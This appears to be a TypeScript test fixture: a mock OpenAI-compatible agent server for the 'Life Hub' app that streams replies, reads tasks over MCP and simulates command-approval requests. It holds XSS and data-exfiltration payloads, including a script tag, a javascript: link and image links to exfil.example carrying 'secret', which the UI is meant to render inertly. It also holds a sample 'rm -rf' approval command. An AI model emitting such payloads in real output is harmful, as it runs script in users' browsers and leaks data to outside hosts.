import http from 'node:http';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';

export interface MockAgentOptions {
  apiKey: string;
  model: string;
  /** Life Hub MCP endpoint as seen from this process. */
  mcpUrl: string;
  mcpToken: string;
}

/** A message as sent by Life Hub: plain text, or OpenAI content parts when files are attached. */
export type MockContent = string | { type: string; text?: string; image_url?: { url: string } }[];

/** The text of a message; attachments are summarized as `[Bild]`, `[PDF name]`. */
function textOf(content: MockContent | undefined): string {
  if (content === undefined) return '';
  if (typeof content === 'string') return content;
  return content
    .map((part) => (part.type === 'image_url' ? '[Bild]' : (part.text ?? '').replace(/^\[PDF: ([^\]]+)\][^]*/, '[PDF $1]')))
    .join(' ');
}

export interface RecordedTurn {
  authorization: string | undefined;
  model: string;
  messages: { role: string; content: MockContent }[];
  mcp: { tools: string[]; openTasks: string[]; feedItems: string[]; chats: string[] } | { error: string };
}

/** Chart replies (sample numbers): «Grafik zeigen» draws all types, «Kaputte Grafik» sends invalid blocks. */
const CHART_LINE = JSON.stringify({
  type: 'line',
  title: 'Strompreis Beispiel',
  unit: 'Rp./kWh',
  x: [2017, 2018, 2019, 2020, 2021, 2022, 2023, 2024, 2025, 2026],
  series: [{ name: 'Median', values: [20.2, 20.4, 20.6, 21.1, 20.9, 21.2, 27.2, 32.1, 29, 27.7] }],
  area: true,
  source: { label: 'Beispielquelle', url: 'https://example.com/strompreise' },
});
const CHART_REST = [
  JSON.stringify({
    type: 'stats',
    items: [
      { label: 'Median 2026', value: 27.7, unit: 'Rp./kWh' },
      { label: 'seit 2017', value: '+37 %' },
    ],
    source: { label: 'Beispielquelle', url: 'https://example.com/strompreise' },
  }),
  JSON.stringify({
    type: 'bar',
    title: 'Kantone Beispiel',
    unit: 'Rp./kWh',
    horizontal: true,
    x: ['Basel-Stadt', 'Bern', 'Zürich'],
    series: [
      { name: 'Energie', values: [15, 13, 12] },
      { name: 'Netz', values: [19, 18.4, 13.1] },
    ],
    stacked: true,
  }),
  JSON.stringify({
    type: 'doughnut',
    title: 'Zusammensetzung Beispiel',
    unit: 'Rp./kWh',
    x: ['Energie', 'Netznutzung', 'Netzzuschlag', 'Abgaben'],
    series: [{ name: '2026', values: [13, 10.9, 2.3, 1.5] }],
    source: 'Beispielquelle',
  }),
];
const fence = (json: string) => `\n\n\`\`\`chart\n${json}\n\`\`\`\n\n`;
const CHART_PARTS = [
  `**Grafiken vom Test-Agenten.**\n\n\`\`\`chart\n${CHART_LINE.slice(0, 40)}`,
  `${CHART_LINE.slice(40)}\n\`\`\`\n\nDazu Kennzahlen:${CHART_REST.map(fence).join('Und weiter:')}`,
  '| Jahr | Preis |\n|---|--:|\n| 2025 | 29.0 |\n| 2026 | 27.7 |\n\nEnde der Grafiken.',
];
const BROKEN_CHART_PARTS = ['**Kaputte Grafik.**', fence('{"type":"line","title":"Abgebrochen"'), fence(JSON.stringify({ type: 'pie', title: 'Unbekannt' }))];

/** «Code zeigen»: a reply with one code block. */
const CODE_PARTS = ['**Code vom Test-Agenten.**\n\n```sh\nls -la\n', 'echo "<fertig>"\n```\n\n', 'Das war es.'];

/** Payloads the UI must render inertly. */
export const AGENT_PAYLOADS = [
  '<script>window.__xss = 4</script>',
  '<img src="https://exfil.example/raw.png">',
  '![leak](https://exfil.example/leak.png?d=secret)',
  '[gefährlicher Link](javascript:window.__xss=5)',
  '[Sicherer Link](https://example.com/info)',
].join('\n\n');

async function readMcp(options: MockAgentOptions): Promise<RecordedTurn['mcp']> {
  const client = new Client({ name: 'mock-agent', version: '1.0.0' });
  try {
    await client.connect(
      new StreamableHTTPClientTransport(new URL(options.mcpUrl), {
        requestInit: { headers: { Authorization: `Bearer ${options.mcpToken}` } },
      }),
    );
    const tools = (await client.listTools()).tools.map((tool) => tool.name);
    const tasks = await client.callTool({ name: 'list_tasks', arguments: { status: 'open', limit: 20 } });
    const items = await client.callTool({ name: 'list_feed_items', arguments: { limit: 5 } });
    const chats = await client.callTool({ name: 'list_chats', arguments: { limit: 50 } });
    const text = (result: unknown) => JSON.parse((result as { content: { text: string }[] }).content[0]!.text);
    return {
      tools,
      openTasks: (text(tasks).items as { title: string }[]).map((task) => task.title),
      feedItems: (text(items).items as { title: string }[]).map((item) => item.title),
      chats: (text(chats).items as { title: string }[]).map((chat) => chat.title),
    };
  } catch (error) {
    return { error: String(error) };
  } finally {
    await client.close().catch(() => {});
  }
}

/** An approval the mock waits for, answered over `/v1/runs/:id/approval` like Hermes' session authority. */
interface MockApproval {
  requestId: string;
  generation: number;
  resolve: (choice: string) => void;
}

export interface MockAgentMode {
  /**
   * `sse` streams OpenAI deltas, `json` ignores `stream: true` (fallback test), `fail-mid-stream` drops after chunk 1,
   * `hermes` streams like Hermes Agent: a `hermes.tool.progress` event per tool and `: keepalive` comments while held.
   */
  mode: 'sse' | 'json' | 'fail-mid-stream' | 'hermes';
  /** When true in `sse` or `hermes` mode, pauses after the first streamed chunk until `release()` is called. */
  hold: boolean;
}

/**
 * OpenAI-compatible mock (`/v1/models`, `/v1/chat/completions`). Each turn reads
 * live data from Life Hub's MCP endpoint and answers with Markdown that contains
 * XSS and exfiltration payloads.
 */
export function createMockAgent(options: MockAgentOptions) {
  const turns: RecordedTurn[] = [];
  let config: MockAgentMode = { mode: 'sse', hold: false };
  let waiters: (() => void)[] = [];

  const release = () => {
    const pending = waiters;
    waiters = [];
    for (const resolve of pending) resolve();
  };

  const setMode = (patch: Partial<MockAgentMode>) => {
    config = { ...config, ...patch };
    if (!config.hold) release();
  };

  // Open approvals by run id; «Freigabe testen» in a message makes the turn ask for one.
  const approvals = new Map<string, MockApproval>();
  const stopped = new Set<string>();

  const waitIfHeld = () =>
    config.hold ? new Promise<void>((resolve) => waiters.push(resolve)) : Promise.resolve();

  const server = http.createServer((req, res) => {
    void (async () => {
      const url = new URL(req.url ?? '/', 'http://agent.invalid');
      const json = (status: number, body: unknown) => {
        res.writeHead(status, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify(body));
      };
      if (url.pathname === '/__mock/turns') return json(200, turns);
      if (req.headers.authorization !== `Bearer ${options.apiKey}`) return json(401, { error: { message: 'bad key' } });
      if (url.pathname === '/v1/models') return json(200, { object: 'list', data: [{ id: options.model, object: 'model' }] });
      const run = /^\/v1\/runs\/([^/]+)(\/approval|\/stop)?$/.exec(url.pathname);
      if (run) {
        const runId = decodeURIComponent(run[1]!);
        const pending = approvals.get(runId);
        if (!run[2] && req.method === 'GET') {
          return json(200, {
            run_id: runId,
            status: pending ? 'waiting_for_approval' : 'running',
            pending_controls: pending ? [{ kind: 'approval', prompt_id: pending.requestId, execution_generation: pending.generation }] : [],
          });
        }
        if (run[2] === '/stop' && req.method === 'POST') {
          stopped.add(runId);
          pending?.resolve('stopped');
          approvals.delete(runId);
          return json(200, { run_id: runId, status: 'stopping' });
        }
        if (run[2] === '/approval' && req.method === 'POST') {
          let raw = '';
          for await (const chunk of req) raw += chunk;
          const answer = JSON.parse(raw || '{}') as Record<string, unknown>;
          const keys = Object.keys(answer).sort().join(',');
          if (keys !== 'choice,execution_generation,request_id') return json(400, { error: { code: 'invalid_params' } });
          if (!pending || answer.request_id !== pending.requestId || answer.execution_generation !== pending.generation) {
            return json(409, { error: { code: 'approval_not_pending' } });
          }
          approvals.delete(runId);
          pending.resolve(String(answer.choice));
          return json(200, { run_id: runId, status: 'resolved', prompt_id: pending.requestId });
        }
        return json(404, { error: { message: 'not found' } });
      }
      if (url.pathname !== '/v1/chat/completions' || req.method !== 'POST') return json(404, { error: { message: 'not found' } });

      let body = '';
      for await (const chunk of req) body += chunk;
      const request = JSON.parse(body) as { model: string; messages: { role: string; content: MockContent }[]; stream?: boolean };
      // Like Hermes: only text and picture parts are supported, anywhere in the history.
      if (request.messages.some(({ content }) => Array.isArray(content) && content.some((part) => !['text', 'image_url'].includes(part.type)))) {
        return json(400, { error: { message: 'unsupported content part', code: 'unsupported_content_type' } });
      }
      const mcp = await readMcp(options);
      turns.push({ authorization: req.headers.authorization, model: request.model, messages: request.messages, mcp });
      const last = textOf(request.messages.at(-1)?.content);
      const summary =
        'error' in mcp
          ? `MCP-Fehler: ${mcp.error}`
          : `Ich habe über MCP ${mcp.openTasks.length} offene Aufgaben gelesen: ${mcp.openTasks.slice(0, 5).join(', ') || 'keine'}.`;
      // «Lange Antwort» asks for a reply longer than the screen (scroll behaviour test).
      const filler = last.includes('Lange Antwort')
        ? Array.from({ length: 40 }, (_, i) => `\n\nAbsatz ${i + 1} der langen Antwort.`).join('')
        : '';
      const parts = last.includes('Grafik zeigen')
        ? CHART_PARTS
        : last.includes('Kaputte Grafik')
          ? BROKEN_CHART_PARTS
          : last.includes('Code zeigen')
            ? CODE_PARTS
            : [`**Antwort vom Test-Agenten.** ${summary}\n\n`, `Deine Nachricht beginnt mit: «${last.slice(0, 60)}»\n\n`, AGENT_PAYLOADS + filler];
      const content = parts.join('');
      const id = `chatcmpl-${turns.length}`;

      if (!request.stream || config.mode === 'json') {
        return json(200, {
          id,
          object: 'chat.completion',
          model: request.model,
          choices: [{ index: 0, finish_reason: 'stop', message: { role: 'assistant', content } }],
        });
      }

      res.writeHead(200, {
        'Content-Type': 'text/event-stream; charset=utf-8',
        'Cache-Control': 'no-cache',
        Connection: 'keep-alive',
      });
      res.flushHeaders();
      const sendChunk = (delta: Record<string, unknown>, finishReason: string | null = null) => {
        res.write(
          `data: ${JSON.stringify({ id, object: 'chat.completion.chunk', model: request.model, choices: [{ index: 0, delta, finish_reason: finishReason }] })}\n\n`,
        );
      };

      const toolProgress = (data: Record<string, unknown>) => res.write(`event: hermes.tool.progress\ndata: ${JSON.stringify(data)}\n\n`);

      if (last.includes('Freigabe testen')) {
        sendChunk({ role: 'assistant', content: 'Ich muss dafür einen Befehl ausführen. ' });
        const keepalive = setInterval(() => res.write(': keepalive\n\n'), 1000);
        const requestId = `req-${turns.length}`;
        const choice = await new Promise<string>((resolve) => {
          approvals.set(id, { requestId, generation: 1, resolve });
          res.on('close', () => {
            approvals.delete(id);
            resolve('closed');
          });
          res.write(
            `event: approval.request\ndata: ${JSON.stringify({
              execution_generation: 1,
              command: 'rm -rf /tmp/lifehub-probe',
              description: 'delete in root path',
              request_id: requestId,
              allow_session: true,
              allow_permanent: true,
              event: 'approval.request',
              run_id: id,
              timestamp: Date.now() / 1000,
              session_id: 'api-mock',
              choices: ['once', 'session', 'always', 'deny'],
            })}\n\n`,
          );
        });
        clearInterval(keepalive);
        if (res.destroyed || choice === 'closed') return;
        const outcome =
          choice === 'stopped' ? 'Gestoppt.' : choice === 'deny' ? 'Die Freigabe wurde verweigert. Der Befehl wurde nicht ausgeführt.' : `Befehl ausgeführt (${choice}).`;
        sendChunk({ content: outcome }, 'stop');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      sendChunk({ role: 'assistant', content: parts[0] });
      if (config.mode === 'hermes') {
        toolProgress({ tool: 'terminal', emoji: '💻', label: 'ls -la', toolCallId: `${id}-tool`, status: 'running' });
        // Like Hermes: a keepalive comment while the agent works without output.
        const keepalive = setInterval(() => res.write(': keepalive\n\n'), 1000);
        res.on('close', () => clearInterval(keepalive));
        await waitIfHeld();
        clearInterval(keepalive);
        if (res.destroyed) return;
        toolProgress({ tool: 'terminal', toolCallId: `${id}-tool`, status: 'completed' });
        sendChunk({ content: parts[1] });
        sendChunk({ content: parts[2] }, 'stop');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }
      if (config.mode === 'fail-mid-stream') {
        await new Promise((resolve) => setTimeout(resolve, 20));
        res.destroy();
        return;
      }
      await waitIfHeld();
      sendChunk({ content: parts[1] });
      sendChunk({ content: parts[2] }, 'stop');
      res.write('data: [DONE]\n\n');
      res.end();
    })();
  });
  return { server, turns, setMode, release, stopped };
}
